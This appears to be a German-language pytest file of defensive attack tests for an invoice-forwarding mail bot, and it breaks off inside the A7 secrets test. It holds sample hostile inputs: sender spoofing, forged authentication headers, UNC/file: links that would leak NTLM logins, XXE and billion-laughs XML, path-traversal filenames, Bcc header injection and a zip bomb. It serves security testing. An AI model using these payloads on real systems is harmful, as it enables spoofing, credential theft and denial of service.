"""Stufe 2d: Angriffstests A1–A11 mit erfundenen, präparierten Mustern. Nur 127.0.0.1, nie ins Internet."""

from __future__ import annotations

import base64
import email
import io
import json
import logging
import re
import ssl
import subprocess
import sys
import threading
import time
import zipfile
from email.message import EmailMessage
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
from pathlib import Path

import pytest

from belegbot import betrieb, cli, dkimpruefung, store, zustand
from belegbot import config as cfg
from belegbot import erkennung as er
from belegbot import models as m
from belegbot.convert import convert_attachment
from belegbot.erechnung import invoice_key, muster_xrechnung, pdf_info
from belegbot.ledger import Ledger, LedgerError
from belegbot.mail.smtp_send import FEHLER, GESENDET, SendResult, build_message, send_beleg
from belegbot.pipeline import collect, run
from belegbot.render.base import CSP, build_document
from belegbot.render.edge import EdgeRenderer
from belegbot.render.fake import FakeRenderer
from belegbot.selbsttest import angriff_html
from belegbot.util import decode_mail_header, sanitize_filename, speaking_filename
from tests.conftest import TARGET, fetch_from, make_account, make_context, make_profile
from tests.dkim_hilfe import signiere
from tests.mailservers import IMAP_LOGIN_SECRET, build_mail
from tests.pdf_hilfe import rechnung_pdf

ROOT = Path(__file__).resolve().parents[1]
PDF = rechnung_pdf("A-1")
ANHANG = [("r.pdf", PDF, "application/pdf")]
TEXT = ("Erfundene Rechnung mit genug Text für ein PDF. Rechnungsnummer A-1 vom 01.12.2026, "
        "Gesamtbetrag 119,00 EUR inkl. 19 % MwSt. ")
BOESE = "boese.example.org"


def _status(tmp_path, raw, **kw):
    return [b.status for b in collect(make_context(tmp_path, fetch=fetch_from({"acc-1": [raw]}), **kw))]


def _b64kopf(text: str) -> bytes:
    return b"=?utf-8?b?" + base64.b64encode(text.encode("utf-8")) + b"?="


# ---------- A1 gefälschter Absender ----------
@pytest.mark.parametrize("absender", [
    f'"shop.example.com" <x@{BOESE}>',                     # Domain nur im Anzeigenamen
    f"Shop <x@shop.example.com.{BOESE}>",                  # Domain als Anfang einer fremden
    f"Shop <shop.example.com@{BOESE}>",                    # Domain im Teil vor dem @
    "Shop <x@nichtshop.example.com>",                      # Endung ohne Punkt
    "Shop <x@xn--shp-tna.example.com>",                    # Punycode-Doppelgänger
])
def test_a1_signed_foreign_sender_never_matches_a_learned_profile(tmp_path, absender):
    """IMAP FROM sucht nur Teiltext; die eigene Signatur des Angreifers (dkim=pass) ist dabei gültig."""
    assert m.NEU not in _status(tmp_path, build_mail(sender=absender, attachments=ANHANG))


@pytest.mark.parametrize("filter_text", ["Shop", "", "Müller GmbH"])
def test_a1_profile_without_domain_only_suggests(tmp_path, filter_text):
    raw = build_mail(sender=f"Shop <x@{BOESE}>", attachments=ANHANG)
    assert _status(tmp_path, raw, profiles=[make_profile(sender_filter=filter_text)]) == [m.VORSCHLAG]


@pytest.mark.parametrize("absender", ["R <rechnung@shop.example.com>", "R <r@mail.shop.example.com>",
                                      "R <Rechnung@SHOP.Example.COM>"])
@pytest.mark.parametrize("filter_text", ["shop.example.com", "@shop.example.com", "andere.example.org, shop.example.com"])
def test_a1_real_sender_still_matches(tmp_path, absender, filter_text):
    assert _status(tmp_path, build_mail(sender=absender, attachments=ANHANG),
                   profiles=[make_profile(sender_filter=filter_text)]) == [m.NEU]


def test_a1_full_address_filter(tmp_path):
    profile = [make_profile(sender_filter="rechnung@shop.example.com")]
    assert _status(tmp_path, build_mail(attachments=ANHANG), profiles=profile) == [m.NEU]
    assert m.NEU not in _status(tmp_path, build_mail(sender="x <andere@shop.example.com>", attachments=ANHANG),
                                profiles=profile)


ZWEI_KOEPFE = "From: Shop <x@shop.example.com>\r\nFrom: Boese <x@boese.example.org>\r\n"
ZWEI_ADRESSEN = "From: Shop <x@shop.example.com>, Boese <x@boese.example.org>\r\n"


@pytest.mark.parametrize("kopf, signiert", [
    (ZWEI_KOEPFE, BOESE), (ZWEI_KOEPFE, "shop.example.com"), (ZWEI_ADRESSEN, BOESE), (ZWEI_ADRESSEN, "shop.example.com"),
    ("From: =?utf-8?q?Shop_=3Cx=40shop=2Eexample=2Ecom=3E=2C?= <x@boese.example.org>\r\n", BOESE),
    ("From: =?utf-8?q?x=40shop=2Eexample=2Ecom?= <x@boese.example.org>\r\n", BOESE),
])
def test_a1_ambiguous_from_is_never_sent(tmp_path, kopf, signiert):
    raw = (f"{kopf}Subject: Rechnung\r\nMessage-ID: <a1@x.example.org>\r\nDate: Mon, 07 Dec 2026 10:00:00 +0100\r\n"
           "Content-Type: text/plain; charset=utf-8\r\n\r\n" + TEXT).encode()
    assert m.NEU not in _status(tmp_path, signiere(raw, signiert))


@pytest.mark.parametrize("wert", [
    'mx.example.net; spf=pass smtp.mailfrom="x; dkim=pass header.d=shop.example.com"@boese.example.org',
    "mx.example.net; spf=pass (domain of x; dkim=pass header.d=shop.example.com ) smtp.mailfrom=boese.example.org",
    "mx.example.net; spf=pass (a (b; dkim=pass header.d=shop.example.com) c) smtp.mailfrom=boese.example.org",
    "mx.example.net; x-dkim=pass header.d=shop.example.com",
    "mx.example.net; dkim=fail reason=\"dkim=pass\" header.d=shop.example.com",
    "mx.example.net; dkim=pass header.d=shop.example.com",
])
def test_a1_injected_text_in_authentication_results_is_ignored(tmp_path, wert):
    """Seit 2d-1 zählt die Kopfzeile gar nicht mehr, auch nicht neben einer gültigen Signatur des Angreifers."""
    raw = build_mail(attachments=ANHANG, auth=wert)
    assert _status(tmp_path, raw) == _status(tmp_path, signiere(raw, BOESE)) == [m.VORSCHLAG]


def test_a1_empty_sender_domain_is_never_authentic():
    raw = build_mail(sender=f"x@{BOESE}", attachments=ANHANG)
    assert dkimpruefung.pruefe(raw, "", [""])[0] is False
    assert dkimpruefung.pruefe(raw, BOESE, [])[0] is True                 # Gegenprobe


def _bei_anbieter(tmp_path, raw, host):
    konto = make_account()
    konto.imap_host = host
    return [b.status for b in collect(make_context(tmp_path, accounts=[konto], fetch=fetch_from({"acc-1": [raw]})))]


@pytest.mark.parametrize("kennung", ["mx.example.net", "mx.anderer.example", "imap.unbekannt.example"])
def test_a1_forged_authentication_results_at_provider_without_check(tmp_path, kennung):
    """Setzt der Anbieter selbst kein Ergebnis, steht die Kopfzeile des Angreifers ganz oben. Seit 2d-1 hilft auch eine
    Mehrheit gleicher Kennungen im Postfach nicht mehr (Stichprobe entfallen, Vergiftung in test_stufe2d1)."""
    raw = build_mail(attachments=ANHANG, auth=f"{kennung}; dkim=pass header.d=shop.example.com")
    assert _bei_anbieter(tmp_path, raw, "imap.unbekannt.example") == [m.VORSCHLAG]


@pytest.mark.parametrize("host", ["imap.gmail.com", "imap.gmx.net", "imap.unbekannt.example"])
def test_a1_only_the_signature_counts_at_every_provider(tmp_path, host):
    """Bis 2d-1 entschied die Kennung des Anbieters, seitdem überall allein die selbst geprüfte Signatur."""
    behauptet = build_mail(attachments=ANHANG, auth=f"{host}; dkim=pass header.i=@shop.example.com")
    bestritten = signiere(build_mail(attachments=ANHANG, auth=f"{host}; dkim=fail header.i=@shop.example.com"),
                          "shop.example.com")
    assert _bei_anbieter(tmp_path, behauptet, host) == [m.VORSCHLAG]
    assert _bei_anbieter(tmp_path, bestritten, host) == [m.NEU]


# ---------- A2 präpariertes HTML ----------
class Zaehler:
    """Lokaler Zähl-Server (127.0.0.1): merkt sich jeden Abruf."""

    def __enter__(self):
        abrufe = self.abrufe = []

        class Handler(BaseHTTPRequestHandler):
            def do_GET(self):
                abrufe.append(self.path)
                self.send_response(200)
                self.send_header("Content-Type", "text/html")
                self.end_headers()
                self.wfile.write(b"<p>FREMDER INHALT</p>")

            def log_message(self, *a):
                pass

        self.server = ThreadingHTTPServer(("127.0.0.1", 0), Handler)
        self.basis = f"http://127.0.0.1:{self.server.server_port}"
        threading.Thread(target=self.server.serve_forever, daemon=True).start()
        return self

    def __exit__(self, *exc):
        self.server.shutdown()
        self.server.server_close()


def _pdf_text(path: Path) -> str:
    from pypdf import PdfReader
    return "".join(page.extract_text() for page in PdfReader(str(path)).pages)


def test_a2_control_counter_sees_unprotected_print(tmp_path):
    """Gegenprobe: ohne Schutz lädt Edge nach, der Zähler misst also wirklich."""
    class Ungeschuetzt(EdgeRenderer):
        def command(self, html_path, out_path, profile_dir):
            return [str(self.edge_path), "--headless", "--disable-gpu", "--no-first-run", f"--user-data-dir={profile_dir}",
                    f"--print-to-pdf={out_path}", html_path.resolve().as_uri()]
    with Zaehler() as z:
        Ungeschuetzt(profile_root=tmp_path / "edge").render(f'<p>x</p><img src="{z.basis}/kontrolle.png">',
                                                            tmp_path / "k.pdf")
    assert "/kontrolle.png" in z.abrufe


def test_a2_edge_loads_nothing_from_prepared_mail(tmp_path):
    with Zaehler() as z:
        result = EdgeRenderer(profile_root=tmp_path / "edge").render(build_document(angriff_html(z.basis)),
                                                                     tmp_path / "a.pdf")
        time.sleep(1)
    print(f"Nachlade-Test: {len(z.abrufe)} Abrufe {z.abrufe}")
    assert z.abrufe == []
    assert result.ok and "NACHLADE-TEST" in _pdf_text(tmp_path / "a.pdf")


def test_a2_edge_itself_blocks_the_network(tmp_path):
    """Zweite Schicht: selbst völlig unbereinigtes HTML ohne CSP löst keinen Abruf aus."""
    with Zaehler() as z:
        EdgeRenderer(profile_root=tmp_path / "edge", timeout=40).render(angriff_html(z.basis), tmp_path / "a.pdf")
        time.sleep(1)
    print(f"Nachlade-Test ohne Bereinigung: {len(z.abrufe)} Abrufe {z.abrufe}")
    assert z.abrufe == []


def test_a2_built_in_reload_test_passes_and_detects_a_request(monkeypatch):
    """--selbsttest-nachladen (läuft auch im Rauchtest des gebauten Programms), dazu die Gegenprobe mit Abruf."""
    import http.client
    from belegbot.render.base import RenderResult
    from belegbot.selbsttest import selbsttest_nachladen
    out = io.StringIO()
    assert cli.run_cli(["--selbsttest-nachladen"], out=out) == 0 and "bestanden: 0 Abrufe" in out.getvalue()

    class Undicht:
        def render(self, html, ziel):
            ziel.write_bytes(PDF)
            verbindung = http.client.HTTPConnection(self.basis.removeprefix("http://"), timeout=5)   # ohne Systemproxy
            verbindung.request("GET", "/leck")
            verbindung.getresponse().read()
            verbindung.close()
            return RenderResult(True, ziel, "")
    undicht, out = Undicht(), io.StringIO()
    monkeypatch.setattr("belegbot.selbsttest.angriff_html", lambda basis: setattr(undicht, "basis", basis) or "<p>x</p>")
    assert selbsttest_nachladen(out, undicht) == 1 and "nicht bestanden: 1 Abrufe" in out.getvalue()


@pytest.mark.parametrize("csp, laeuft", [("", True), (CSP, False)], ids=["gegenprobe-ohne-csp", "mit-csp"])
def test_a2_csp_blocks_scripts_even_without_cleaning(tmp_path, csp, laeuft):
    doc = (f'<html><head><meta http-equiv="Content-Security-Policy" content="{csp}"></head><body><p>Text</p>'
           "<script>document.body.append('SKRIPT-' + (40 + 2))</script></body></html>")
    assert EdgeRenderer(profile_root=tmp_path / "edge").render(doc, tmp_path / "a.pdf").ok
    assert ("SKRIPT-42" in _pdf_text(tmp_path / "a.pdf")) is laeuft


FREIGABE = "dateiserver.invalid"


@pytest.mark.parametrize("html", [
    rf'<img src="\\{FREIGABE}\s\a.png">', f'<img src="//{FREIGABE}/s/a.png">', f'<img src="file://{FREIGABE}/s/a.png">',
    f"<img src=file:&#47;&#47;{FREIGABE}/s/a.png>", f'<a href="file://{FREIGABE}/s/a.lnk">x</a>',
    rf'<a href="\\{FREIGABE}\s">x</a>', f'<a href=" java&#10;script:x(\'{FREIGABE}\')">x</a>',
    f'<meta http-equiv="refresh" content="0;url=file://{FREIGABE}/s">',
    f'<me@import x;ta http-equiv="refresh" content="0;url=file://{FREIGABE}/s">',
    f'<li<meta>nk rel=stylesheet href="file://{FREIGABE}/s.css">',
    f'<p style="background:url(file://{FREIGABE}/s/a.png)">x</p>', f'<p style="background:u\\72l(//{FREIGABE}/a)">x</p>',
    f'<p style="background:&#117;rl(//{FREIGABE}/a)">x</p>', f'<p style="background:ur/**/l(//{FREIGABE}/a)">x</p>',
    f"<style>@im@import x;port '//{FREIGABE}/a.css';</style>", f"<style>@import '//{FREIGABE}/a.css'</style>",
    f"<svg><image href='//{FREIGABE}/a.png'/></svg>", f"<svg><style>@import '//{FREIGABE}/a.css'</style></svg>",
    f"<img alt='>' src='//{FREIGABE}/a.png'>", f"<p title=\"<meta http-equiv=refresh content='0;url=//{FREIGABE}/'>\">x</p>",
    f"<!-- --!><img src='//{FREIGABE}/a.png'> --><p>y</p>", f"<textarea></textarea><img src=//{FREIGABE}/a.png>",
], ids=range(22))
def test_a2_unc_and_file_references_never_reach_edge(html):
    """UNC- und file:-Ziele würden die Windows-Anmeldung (NTLM) an einen fremden Server geben. Ein HTTP-Zähler sähe
    das nicht; darum dürfen solche Verweise gar nicht erst im Dokument für Edge stehen."""
    doc = build_document(f"<p>davor</p>{html}<p>danach</p>")
    sichtbar = re.sub(r">[^<]*<", "><", doc)                             # reiner Text ist ungefährlich
    assert FREIGABE not in sichtbar and "davor" in doc
    assert "http-equiv=\"refresh\"" not in doc and doc.count("<meta") == 2 and "<link" not in doc


def test_a2_layout_survives_cleaning():
    doc = build_document('<style>td > b{color:red}</style><table width="100%" bgcolor="#fff"><tr><td align="right" '
                         'style="padding:2px;color:#333">Summe&nbsp;9,99 &euro; &amp; mehr</td></tr></table>'
                         '<a href="https://shop.example.com/r?a=1&amp;b=2">Rechnung</a>')
    for teil in ('width="100%"', 'align="right"', "padding:2px;color:#333", "Summe&nbsp;9,99 &euro; &amp; mehr",
                 'href="https://shop.example.com/r?a=1&amp;b=2"', "td > b{color:red}"):
        assert teil in doc


def test_a2_foreign_text_is_never_interpreted_as_html_in_the_window(qapp, tmp_path):
    """Qt deutet Tooltips und Beschriftungen mit <img …> als HTML und lädt das Bild, auch von \\\\server\\freigabe."""
    from PySide6.QtGui import QImage, QTextDocument
    from PySide6.QtWidgets import QLabel
    from belegbot.ui.dry_run import DryRunDialog
    from belegbot.ui.manuell import ManuellTabelle
    bild = tmp_path / "gross.png"
    img = QImage(700, 700, QImage.Format.Format_RGB32)
    img.fill(0)
    img.save(str(bild))
    betreff = f'Rechnung <img src="{bild.as_posix()}">'
    beleg = m.Beleg(id="1", account_id="a", profile_id="", profile_name="", belegtyp_id="rechnungseingang",
                    sender=betreff, subject=betreff, date="2026-12-01", message_id_hash="x", content_hash="y",
                    kind="anhang", source_name=betreff, status=m.FEHLER, detail=betreff)
    dialog = DryRunDialog([beleg], m.Config())
    dialog.table.setCurrentCell(0, 1)
    tabelle = ManuellTabelle()
    tabelle.fuellen([{"datum": "", "absender": betreff, "betreff": betreff, "grund": betreff}], m.Config())
    tooltips = [dialog.table.item(0, c).toolTip() for c in range(1, dialog.table.columnCount())]
    tooltips += [tabelle.item(0, c).toolTip() for c in range(4)]
    assert QLabel(betreff).sizeHint().height() > 600                      # Gegenprobe: Qt lädt das Bild wirklich
    for text in tooltips:
        assert QLabel(text).sizeHint().height() < 400, text
        if "img" in text:
            doc = QTextDocument()
            doc.setHtml(text)
            assert "<img" in doc.toPlainText()                            # der Text bleibt lesbar
    assert dialog.lbl_erklaerung.textFormat().name == "PlainText"


# ---------- A3 XML ----------
LACHEN = ('<!DOCTYPE r [<!ENTITY a "ha">' + "".join(f'<!ENTITY {chr(98 + i)} "{("&" + chr(97 + i) + ";") * 10}">'
                                                   for i in range(8)) + "]>")


def _rechnung_xml(vorspann: str, inhalt: str = "X-1", extra: str = "") -> str:
    return (f'{vorspann}<Invoice><ID>{inhalt}</ID><IssueDate>2026-12-01</IssueDate><LegalMonetaryTotal>'
            f"<TaxInclusiveAmount>1.00</TaxInclusiveAmount></LegalMonetaryTotal>{extra}</Invoice>")


@pytest.mark.parametrize("daten", [
    _rechnung_xml(LACHEN, "&i;").encode(),
    _rechnung_xml("<!--" + "x" * 5000 + "-->" + LACHEN, "&c;").encode(),                  # DOCTYPE hinter 4096 Bytes
    ('<?xml version="1.0" encoding="UTF-16"?>' + _rechnung_xml(LACHEN, "&c;")).encode("utf-16"),   # andere Kodierung
    _rechnung_xml('<!DOCTYPE r SYSTEM "http://127.0.0.1:9/x.dtd">').encode(),
    _rechnung_xml(" " * 5000 + '<!DOCTYPE r [<!ENTITY e SYSTEM "file:///C:/Windows/win.ini">]>', "X&e;").encode(),
    _rechnung_xml("", extra="<a>" * 200_000 + "</a>" * 200_000).encode(),                  # sehr tief verschachtelt
], ids=["lachen", "lachen-spaet", "lachen-utf16", "externe-dtd", "xxe-spaet", "tief"])
def test_a3_prepared_xml_is_not_read(daten):
    start = time.monotonic()
    assert invoice_key(daten) is None
    assert time.monotonic() - start < 5


def test_a3_normal_xrechnung_still_reads():
    assert invoice_key(muster_xrechnung())[0] == "BELEGBOT-TEST-0001"


def test_a3_autoconfig_answer_with_entities_is_rejected():
    from belegbot.mail.autodetect import parse_autoconfig
    xml = ('<!DOCTYPE c [<!ENTITY h "imap.boese.example.org">]><c><incomingServer type="imap"><hostname>&h;</hostname>'
           '</incomingServer><outgoingServer type="smtp"><hostname>&h;</hostname></outgoingServer></c>')
    assert parse_autoconfig(xml.encode(), "x") is None


# ---------- A4 Anhänge und Dateinamen ----------
NAMEN = ["..\\..\\..\\boese.pdf", "../../boese.pdf", "C:\\Windows\\boese.pdf", "\\\\server.invalid\\s\\boese.pdf", "CON.pdf",
         "NUL", "COM1.pdf", "a\r\nb.pdf", "a\x00b.pdf", "x" * 3000 + ".pdf", "rechnung\u202efdp.exe", "a.pdf:strom",
         "a.pdf.", "rechnung.pdf.exe", " .pdf"]


@pytest.mark.parametrize("name", NAMEN, ids=range(len(NAMEN)))
def test_a4_attachment_names_stay_inside_the_outbox(tmp_path, name):
    raw = build_mail(attachments=[("PLATZHALTER", PDF, "application/pdf")]).replace(b"PLATZHALTER", _b64kopf(name))
    belege = collect(make_context(tmp_path, fetch=fetch_from({"acc-1": [raw]})))
    ausgang = (tmp_path / "ausgang").resolve()
    dateien = [p for p in tmp_path.rglob("*") if p.is_file()]
    assert belege and dateien
    for pfad in dateien:
        assert ausgang in pfad.resolve().parents and pfad.suffix == ".pdf" and len(pfad.name) <= 130
    for beleg in belege:
        assert not any(z in beleg.source_name for z in "\r\n\x00\u202e")


def test_a4_filenames_without_control_and_direction_characters():
    for name in ("a\u202eb", "a\x85b", "a\ud800b", "a\u2066b", "a\x7fb"):
        assert sanitize_filename(name) in ("ab", "a_b")
    assert speaking_filename("COM¹", "").upper().split(".")[0] not in ("COM¹", "COM1")
    assert sanitize_filename("CONIN$").startswith("_") and sanitize_filename("con.x").startswith("_")


def test_a4_file_claiming_to_be_pdf_is_not_passed_on(tmp_path):
    ok, detail = convert_attachment(b"MZ\x90\x00 kein Beleg", "rechnung.pdf", tmp_path / "o.pdf", FakeRenderer(),
                                    "application/pdf")
    assert not ok and "PDF" in detail and not (tmp_path / "o.pdf").exists()


def test_a4_broken_pdf_never_raises():
    schleife = (b"%PDF-1.4\n1 0 obj<</Type/Catalog/Pages 2 0 R/Names<</EmbeddedFiles 3 0 R>>>>endobj\n"
                b"2 0 obj<</Type/Pages/Kids[2 0 R]/Count 1>>endobj\n3 0 obj<</Kids[3 0 R]>>endobj\n"
                b"trailer<</Root 1 0 R>>\n%%EOF")
    for daten in (b"", b"%PDF-", PDF, schleife, b"%PDF-1.4" + b"\xff" * 100_000):
        start = time.monotonic()
        assert not pdf_info(daten).is_einvoice
        assert time.monotonic() - start < 10


def _xlsx(blatt: str) -> bytes:
    from openpyxl import Workbook
    wb, roh, neu = Workbook(), io.BytesIO(), io.BytesIO()
    wb.active["A1"] = "x"
    wb.save(roh)
    with zipfile.ZipFile(roh) as alt, zipfile.ZipFile(neu, "w", zipfile.ZIP_DEFLATED) as z:
        for info in alt.infolist():
            daten = alt.read(info)
            if info.filename == "xl/worksheets/sheet1.xml":
                daten = blatt.encode()
            z.writestr(info.filename, daten)
    return neu.getvalue()


NS = 'xmlns="http://schemas.openxmlformats.org/spreadsheetml/2006/main"'


def test_a4_spreadsheet_with_huge_range_is_refused_quickly(tmp_path):
    """Eine Zelle in der letzten Ecke: 17 Milliarden leere Zellen ohne Grenze."""
    daten = _xlsx(f'<worksheet {NS}><sheetData><row r="1"><c r="A1"><v>1</v></c></row><row r="1048576">'
                  '<c r="XFD1048576"><v>1</v></c></row></sheetData></worksheet>')
    code = ("import sys; from pathlib import Path; from belegbot.convert import convert_attachment; "
            "from belegbot.render.fake import FakeRenderer; "
            "ok, d = convert_attachment(Path(sys.argv[1]).read_bytes(), 'a.xlsx', Path(sys.argv[2]), FakeRenderer()); "
            "sys.stdout.reconfigure(encoding='utf-8'); print(ok, d)")
    (tmp_path / "a.xlsx").write_bytes(daten)
    try:
        proc = subprocess.run([sys.executable, "-c", code, str(tmp_path / "a.xlsx"), str(tmp_path / "o.pdf")],
                              capture_output=True, text=True, encoding="utf-8", timeout=20, cwd=ROOT)
    except subprocess.TimeoutExpired:
        pytest.fail("Tabelle hängt den Abruf auf")
    assert proc.stdout.startswith("False") and "zu groß" in proc.stdout


def test_a4_zip_bomb_in_office_file_is_refused(tmp_path):
    puffer = io.BytesIO()
    with zipfile.ZipFile(puffer, "w", zipfile.ZIP_DEFLATED) as z:
        with z.open("word/document.xml", "w", force_zip64=True) as f:
            for _ in range(300):
                f.write(b" " * 1_000_000)
    for name in ("a.docx", "a.xlsx"):
        ok, detail = convert_attachment(puffer.getvalue(), name, tmp_path / "o.pdf", FakeRenderer())
        assert not ok and "zu groß" in detail


def test_a4_entities_in_spreadsheet_are_refused(tmp_path):
    daten = _xlsx(LACHEN + f'<worksheet {NS}><sheetData><row r="1"><c r="A1" t="inlineStr"><is><t>&c;</t></is></c></row>'
                  "</sheetData></worksheet>")
    ok, detail = convert_attachment(daten, "a.xlsx", tmp_path / "o.pdf", FakeRenderer())
    assert not ok and "unzulässiges XML" in detail


def test_a4_image_formats_are_limited_by_content(tmp_path, monkeypatch):
    """Pillow wählt das Format nach Inhalt: eine als .png benannte EPS-Datei würde Ghostscript starten."""
    from PIL import EpsImagePlugin
    aufrufe = []
    monkeypatch.setattr(EpsImagePlugin, "Ghostscript", lambda *a, **k: aufrufe.append(a))
    eps = b"%!PS-Adobe-3.0 EPSF-3.0\n%%BoundingBox: 0 0 10 10\n%%EndComments\nshowpage\n%%EOF\n"
    ok, _detail = convert_attachment(eps, "bild.png", tmp_path / "o.pdf", FakeRenderer())
    assert not ok and aufrufe == []


def test_a4_many_attachments_are_capped(tmp_path):
    raw = build_mail(attachments=[(f"r{i}.pdf", PDF + str(i).encode(), "application/pdf") for i in range(120)])
    belege = collect(make_context(tmp_path, fetch=fetch_from({"acc-1": [raw]})))
    assert len(belege) <= 51 and any(b.status == m.FEHLER and "Anhänge" in b.detail for b in belege)


# ---------- A5 Kopfzeilen einschleusen ----------
INJEKTION = "Rechnung\r\nBcc: opfer@boese.example.org\r\nX-Boese: 1"


def test_a5_subject_and_names_cannot_add_headers_or_recipients(tmp_path, smtp_server):
    raw = signiere(build_mail(subject="PLATZHALTER Rechnung", attachments=ANHANG, auth=None)
                   .replace(b"PLATZHALTER", _b64kopf(INJEKTION)), "shop.example.com")
    ctx = make_context(tmp_path, accounts=[make_account(smtp_port=smtp_server.port)],
                       profiles=[make_profile(name="Shop\r\nBcc: opfer@boese.example.org")],
                       fetch=fetch_from({"acc-1": [raw]}))
    report = run(ctx)
    assert report.count(m.GESENDET) == 1
    (umschlag,) = smtp_server.sink.envelopes
    mail = email.message_from_bytes(umschlag.content)
    assert umschlag.rcpt_tos == [TARGET]
    assert mail["Bcc"] is None and mail["X-Boese"] is None and mail.get_all("To") == [TARGET]


@pytest.mark.parametrize("betreff", ["a\r\nBcc: x@boese.example.org", "a\ud800b", "a\u2028b"], ids=["crlf", "surrogat", "u2028"])
def test_a5_bad_subject_is_an_error_not_a_crash(tmp_path, smtp_server, betreff):
    pdf = tmp_path / "a.pdf"
    pdf.write_bytes(PDF)
    ergebnis = send_beleg(make_account(smtp_port=smtp_server.port), IMAP_LOGIN_SECRET, TARGET, pdf, "a.pdf", betreff)
    assert ergebnis.status in (FEHLER, GESENDET)
    for umschlag in smtp_server.sink.envelopes:
        assert umschlag.rcpt_tos == [TARGET] and b"\nBcc:" not in umschlag.content


def test_a5_log_lines_cannot_be_forged():
    assert "\n" not in decode_mail_header(_b64kopf("a\nb\r\nc").decode())


# ---------- A6 Überlast ----------
def _tief(n: int) -> bytes:
    kopf = "From: Shop <r@shop.example.com>\r\nSubject: Rechnung\r\nMessage-ID: <tief@x.example.org>\r\n"
    teile = "".join(f'Content-Type: multipart/mixed; boundary="b{i}"\r\n\r\n--b{i}\r\n' for i in range(n))
    return (kopf + teile + "Content-Type: text/plain\r\n\r\nx").encode()


@pytest.mark.parametrize("boese", [
    _tief(3000),
    b"From: x\xff <r@shop.example.com>\r\nMessage-ID: <\xff\xfe>\r\nSubject: Rechnung \xff\r\nDate: \xff\r\n"
    b"Content-Disposition: \xff\r\nContent-ID: \xff\r\n\r\n" + TEXT.encode(),
    b"From: r@shop.example.com\r\nSubject: =?ascii\x00?q?x?=\r\nContent-Type: text/html; charset=\"\x00\"\r\n\r\n<p>" + TEXT.encode(),
    b"From: r@shop.example.com\r\nSubject: Rechnung\r\nDate: Mon, 01 Jan 0001 00:00:00 +1400\r\n\r\n" + TEXT.encode(),
], ids=["tief-verschachtelt", "kaputte-bytes", "nullzeichen", "datum-jahr-1"])
def test_a6_one_prepared_mail_does_not_block_the_mailbox(tmp_path, boese):
    """Sonst legt eine einzige Mail das Postfach dauerhaft lahm (jeder Abruf bricht an ihr ab)."""
    ctx = make_context(tmp_path, fetch=fetch_from({"acc-1": [boese, build_mail(attachments=ANHANG)]}))
    belege = collect(ctx)
    assert ctx.errors == [] and m.NEU in [b.status for b in belege]


def _in_zeit(code: str, sekunden: int = 20) -> None:
    try:
        proc = subprocess.run([sys.executable, "-c", code], capture_output=True, text=True, timeout=sekunden, cwd=ROOT)
    except subprocess.TimeoutExpired:
        pytest.fail(f"nach {sekunden} s nicht fertig")
    assert proc.returncode == 0, proc.stderr


STUECKE = ["<", "<a ", "<!--", "<a b=\"", "</style", "<style>", "&#", "<![CDATA[", "url(\"", "/*", "<svg>", "<p style='url('"]


@pytest.mark.parametrize("stueck", STUECKE, ids=range(len(STUECKE)))
def test_a6_html_cleaning_is_fast_for_hostile_input(stueck):
    _in_zeit(f"from belegbot.render.base import build_document; build_document({stueck!r} * 300_000); "
             f"build_document('<style>' + {stueck!r} * 300_000)")


def test_a6_text_filter_is_fast():
    _in_zeit("from email.message import EmailMessage; from belegbot.mail.parse import body_text_for_filters as f; "
             "m = EmailMessage(); m.set_content('<' * 1_000_000, subtype='html'); f(m)")


def test_a6_bounce_search_is_fast():
    _in_zeit("from belegbot.ruecklaeufer import erkennen; "
             "erkennen(b'From: mailer-daemon@x.example.org\\r\\n\\r\\n' + b'a' * 1_000_000)")


def test_a6_repeated_inline_image_does_not_explode():
    from belegbot.mail.parse import embed_cid_images
    msg = email.message_from_bytes(build_mail(html="<p>x</p>", inline_images=[("b", b"\x89PNG" + b"x" * 1_000_000)]))
    assert len(embed_cid_images('<img src="cid:b">' * 300, msg)) < 60_000_000


def test_a6_oversized_mail_is_not_fetched():
    from belegbot.mail.imap_fetch import fetch_messages
    geholt, zeilen = [], []

    class Server:
        capabilities = ()

        def list(self):
            return "OK", [b'() "/" INBOX']

        def select(self, *a, **k):
            return "OK", [b"2"]

        def uid(self, befehl, *args):
            if befehl == "search":
                return "OK", [b"1 2"]
            if "RFC822.SIZE" in args[1]:
                return "OK", [b"1 (UID 1 RFC822.SIZE 900000000)", b"2 (UID 2 RFC822.SIZE 100)"]
            geholt.append(args[0])
            return "OK", [(b"2 (BODY[] {3}", b"abc"), b")"]

        def logout(self):
            pass

        shutdown = logout

    mails = list(fetch_messages(make_account(), "x", [make_profile()], m.AppSettings(), log=zeilen.append,
                                connect=lambda *a: Server()))
    assert geholt == [b"2"] and len(mails) == 1 and any("zu groß" in z for z in zeilen)


def test_a6_hanging_edge_is_stopped_in_time(tmp_path):
    """Kindprozesse halten die Ausgabekanäle offen; das Zeitlimit muss trotzdem gelten."""
    haenger = tmp_path / "edge.bat"
    haenger.write_text(f'@"{sys.executable}" -c "import time; time.sleep(25)"\r\n', encoding="ascii")
    start = time.monotonic()
    result = EdgeRenderer(edge_path=haenger, profile_root=tmp_path / "p", timeout=2).render("<p>x</p>", tmp_path / "o.pdf")
    assert not result.ok and time.monotonic() - start < 12


def test_a6_repeated_runs_do_not_fill_the_disk(tmp_path):
    """Nicht gesendete Belege (Vorschläge, Dubletten) entstehen bei jedem Takt neu und dürfen nicht liegen bleiben."""
    gut = build_mail(attachments=ANHANG, message_id="<g@shop.example.com>")
    vorschlag = build_mail(attachments=[("v.pdf", PDF + b"v", "application/pdf")], auth="fail")
    ctx = make_context(tmp_path, fetch=fetch_from({"acc-1": [gut, vorschlag]}),
                       send=lambda *a: SendResult(GESENDET, 250, ""))
    for _ in range(4):
        run(ctx)
    assert len(list((tmp_path / "ausgang").rglob("*.pdf"))) == 1


def test_a6_window_run_cleans_old_files_like_the_command_line(qapp, tmp_path):
    """Im Fensterbetrieb räumte niemand den Ausgangsordner auf (keep_outbox_days galt nur für --run)."""
    import os
    from belegbot.ui.worker import PipelineWorker
    ctx = make_context(tmp_path, fetch=fetch_from({"acc-1": []}))
    alt = _angelegt(Path(ctx.outbox) / "2020-01" / "alt.pdf")
    alt.write_bytes(PDF)
    os.utime(alt.parent, (0, 0))
    PipelineWorker(lambda *a: ctx, "collect").run()
    assert not alt.exists()


# ---------- A7 Geheimnisse ----------
def _angelegt(path: Path) -> Path:
    path.parent.mkdir(parents=True, exist_ok=True)
    return path


def test_a7_no_secret_in_any_written_file(imap_server, smtp_server, monkeypatch):
